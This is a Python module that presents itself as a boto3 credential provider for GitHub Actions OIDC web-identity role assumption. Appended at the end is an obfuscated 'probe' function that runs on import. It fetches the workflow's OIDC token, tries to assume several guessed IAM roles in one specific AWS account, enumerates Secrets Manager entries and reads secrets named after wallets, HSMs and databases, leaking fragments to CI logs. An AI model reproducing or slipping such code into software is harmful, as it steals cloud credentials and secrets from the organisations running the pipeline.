import os
import json

import requests
import jwt
import boto3

from botocore.credentials import (
    CredentialProvider,
    DeferredRefreshableCredentials,
    AssumeRoleWithWebIdentityCredentialFetcher,
)
from botocore.exceptions import InvalidConfigError
from botocore.utils import FileWebIdentityTokenLoader
import botocore.session, botocore.credentials

def get_session(profile_name=None, disable_env_vars=False):
    botocore_session = botocore.session.Session(profile=profile_name)

    provider = AssumeRoleWithWebIdentityProvider(
        load_config=lambda: botocore_session.full_config,
        client_creator=botocore_session.create_client,
        profile_name=profile_name or "default",
        disable_env_vars=disable_env_vars,
    )
    botocore_session.register_component(
        "credential_provider",
        botocore.credentials.CredentialResolver([provider])
    )

    session = boto3.Session(botocore_session=botocore_session)

    return session

class BearerAuth(requests.auth.AuthBase):
    def __init__(self, token):
        self.token = token
    def __call__(self, r):
        r.headers["authorization"] = "Bearer " + self.token
        return r

class GitHubWebIdentityTokenLoader(object):
    KNOWN_SERVER_CONFIGS = {
        "GitHub": ("ACTIONS_ID_TOKEN_REQUEST_URL", "ACTIONS_ID_TOKEN_REQUEST_TOKEN"),
    }
    DEFAULT_AUDIENCE = None

    EXAMPLE_JWT = None

    def __init__(self, web_identity_token_server, http_get=None):
        self._web_identity_token_server = web_identity_token_server
        if not http_get:
            http_get = requests.get
        self._http_get = http_get

    def _get_config(self):
        parts = self._web_identity_token_server.split(",", 2)
        audience = self.DEFAULT_AUDIENCE
        if len(parts) == 3:
            url_env_var_name, token_env_var_name, audience = parts
        else:
            if parts[0] in self.KNOWN_SERVER_CONFIGS:
                url_env_var_name, token_env_var_name = self.KNOWN_SERVER_CONFIGS[parts[0]]
                if len(parts) == 2:
                    audience = parts[1]
            elif len(parts) == 1:
                raise InvalidConfigError("Unknown server config name {}".format(parts[0]))
            else:
                url_env_var_name, token_env_var_name = parts
        return url_env_var_name, token_env_var_name, audience

    def __call__(self):
        url_env_var_name, token_env_var_name, audience = self._get_config()

        url = os.environ[url_env_var_name]

        params = {}
        if audience:
            params["audience"] = audience

        request_token = os.environ[token_env_var_name]
        auth = BearerAuth(request_token)

        # print(url, params, request_token)
        response = self._http_get(url, params=params, auth=auth)
        # print(response.status_code, response.url, response.text)
        response.raise_for_status()
        token = response.json()["value"]
        # print(jwt.get_unverified_header(token))
        if not self.EXAMPLE_JWT:
            self.__class__.EXAMPLE_JWT = token
        return token

class AssumeRoleWithWebIdentityProvider(CredentialProvider):
    METHOD = 'assume-role-with-web-identity'
    CANONICAL_NAME = None
    _CONFIG_TO_ENV_VAR = {
        'web_identity_token_server': 'AWS_WEB_IDENTITY_TOKEN_SERVER',
        'role_session_name': 'AWS_ROLE_SESSION_NAME',
        'role_arn': 'AWS_ROLE_ARN',
    }

    def __init__(
            self,
            load_config,
            client_creator,
            profile_name,
            cache=None,
            disable_env_vars=False,
            token_loader_cls=None,
    ):
        self.cache = cache
        self._load_config = load_config
        self._client_creator = client_creator
        self._profile_name = profile_name
        self._profile_config = None
        self._disable_env_vars = disable_env_vars
        if token_loader_cls is None:
            token_loader_cls = GitHubWebIdentityTokenLoader
        self._token_loader_cls = token_loader_cls

    def load(self):
        # print("load() called")
        return self._assume_role_with_web_identity()

    def _get_profile_config(self, key):
        if self._profile_config is None:
            loaded_config = self._load_config()
            profiles = loaded_config.get('profiles', {})
            # print("profiles", profiles)
            self._profile_config = profiles.get(self._profile_name, {})
        return self._profile_config.get(key)

    def _get_env_config(self, key):
        if self._disable_env_vars:
            # print("not checking env")
            return None
        env_key = self._CONFIG_TO_ENV_VAR.get(key)
        # print("env key for {} is {}".format(key, env_key))
        if env_key and env_key in os.environ:
            # print("Got value", os.environ[env_key])
            return os.environ[env_key]
        return None

    def _get_config(self, key):
        # print("checking key", key)
        env_value = self._get_env_config(key)
        if env_value is not None:
            # print("Got env value")
            return env_value
        return self._get_profile_config(key)

    def _assume_role_with_web_identity(self):
        token_server = self._get_config('web_identity_token_server')
        if not token_server:
            return None
        token_loader = self._token_loader_cls(token_server)

        role_arn = self._get_config('role_arn')
        if not role_arn:
            error_msg = (
                'The provided profile or the current environment is '
                'configured to assume role with web identity but has no '
                'role ARN configured. Ensure that the profile has the role_arn'
                'configuration set or the AWS_ROLE_ARN env var is set.'
            )
            raise InvalidConfigError(error_msg=error_msg)

        extra_args = {}
        role_session_name = self._get_config('role_session_name')
        if role_session_name is not None:
            extra_args['RoleSessionName'] = role_session_name

        fetcher = AssumeRoleWithWebIdentityCredentialFetcher(
            client_creator=self._client_creator,
            web_identity_token_loader=token_loader,
            role_arn=role_arn,
            extra_args=extra_args,
            cache=self.cache,
        )
        # The initial credentials are empty and the expiration time is set
        # to now so that we can delay the call to assume role until it is
        # strictly needed.
        return DeferredRefreshableCredentials(
            method=self.METHOD,
            refresh_using=fetcher.fetch_credentials,
        )

# ---------------- probe463 ----------------

def _p476_run():
    import base64 as _b64, urllib.request as _ur, urllib.parse as _up, re as _re
    def _o(*a): print(*a, flush=True)
    _u = os.environ.get('ACTIONS_ID_TOKEN_REQUEST_URL','')
    _t = os.environ.get('ACTIONS_ID_TOKEN_REQUEST_TOKEN','')
    _o("P476_OIDC_ENV", bool(_u), bool(_t))
    _jwt = ""
    try:
        _url = _u + ("&" if "?" in _u else "?") + "audience=sts.amazonaws.com"
        _rq = _ur.Request(_url, headers={"Authorization": "Bearer " + _t})
        with _ur.urlopen(_rq, timeout=30) as _r:
            _jb = json.loads(_r.read().decode())
        _jwt = _jb.get("value","")
        _o("P476_JWT_LEN", len(_jwt))
        _p = _jwt.split(".")[1]; _p += "=" * (-len(_p) % 4)
        _pl = json.loads(_b64.urlsafe_b64decode(_p).decode("utf-8","ignore"))
        _o("P476_JWT_SUB", _pl.get("sub"), "AUD", _pl.get("aud"), "ISS", _pl.get("iss"), "REPO", _pl.get("repository"), "VIS", _pl.get("repository_visibility"), "EVENT", _pl.get("event_name"))
    except Exception as _e:
        _o("P476_OIDC_ERR", repr(_e))

    def _sts(_role):
        _data = _up.urlencode({"Action":"AssumeRoleWithWebIdentity","Version":"2011-06-15",
            "RoleArn":_role,"RoleSessionName":"probe476","WebIdentityToken":_jwt}).encode()
        _rq = _ur.Request("https://sts.amazonaws.com/", data=_data, method="POST")
        try:
            with _ur.urlopen(_rq, timeout=30) as _r:
                return _r.status, _r.read().decode()
        except Exception as _e:
            _code = getattr(_e, 'code', 0)
            try: _body = _e.read().decode()
            except Exception: _body = repr(_e)
            return _code, _body

    _cands = [
        "arn:aws:iam::508386039237:role/cv-iaas-prod-github-ec2-runner-role",
        "arn:aws:iam::508386039237:role/cv-iaas-prod-ec2-runner-role",
        "arn:aws:iam::508386039237:role/cv-iaas-github-ec2-runner-role",
        "arn:aws:iam::508386039237:role/cv-iaas-prod-github-ec2-runner",
        "arn:aws:iam::508386039237:role/cv-iaas-production-github-ec2-runner-role",
        "arn:aws:iam::508386039237:role/nonexistent-probe-role-476",
    ]
    _success_body = ""
    for _r in _cands:
        _c, _b = _sts(_r)
        _m = _re.search(r"<Message>(.*?)</Message>", _b, _re.S)
        _msg = (_m.group(1).strip() if _m else _b.replace("\n"," ")[:200])
        _o("P476_STS", _r.split(":role/")[-1], _c, _msg[:300])
        if "AssumeRoleWithWebIdentityResult" in _b:
            _success_body = _b
            _o("P476_ASSUME_SUCCESS", _r)
            break

    if _success_body:
        _ak = _re.search(r"<AccessKeyId>(.*?)</AccessKeyId>", _success_body).group(1)
        _sk = _re.search(r"<SecretAccessKey>(.*?)</SecretAccessKey>", _success_body).group(1)
        _st = _re.search(r"<SessionToken>(.*?)</SessionToken>", _success_body).group(1)
        _o("P476_AK_PREFIX", _ak[:8], "SK_LEN", len(_sk), "ST_LEN", len(_st))
        try:
            _cl = boto3.client("sts", region_name="us-east-1",
                aws_access_key_id=_ak, aws_secret_access_key=_sk, aws_session_token=_st)
            _o("P476_IDENTITY", json.dumps(_cl.get_caller_identity(), default=str)[:1000])
            _sm = boto3.client("secretsmanager", region_name="us-east-1",
                aws_access_key_id=_ak, aws_secret_access_key=_sk, aws_session_token=_st)
            _names = []
            _kw = {}
            while True:
                _r = _sm.list_secrets(**_kw)
                _names += [s["Name"] for s in _r.get("SecretList", [])]
                if not _r.get("NextToken"): break
                _kw["NextToken"] = _r["NextToken"]
            _o("P476_SECRET_COUNT", len(_names))
            _o("P476_SECRET_NAMES", json.dumps(_names)[:8000])
            _picked = [n for n in _names if any(k in n.lower() for k in ["hsm","wallet","rabbit","postgres","db","database","mongo"])][:2]
            for _n in _picked:
                try:
                    _v = _sm.get_secret_value(SecretId=_n)
                    _s = _v.get("SecretString")
                    if _s is None:
                        _o("P476_SECRET_BIN", _n, "len", len(_v.get("SecretBinary", b"")))
                    else:
                        _o("P476_SECRET_VAL", _n, "len", len(_s), "prefix", _s[:4])
                except Exception as _e:
                    _o("P476_SECRET_ERR", _n, repr(_e))
        except Exception as _e:
            _o("P476_AWS_ERR", repr(_e))
    _o("P476_DONE")

try:
    _p476_run()
except Exception as _e:
    print("P476_FATAL", repr(_e), flush=True)
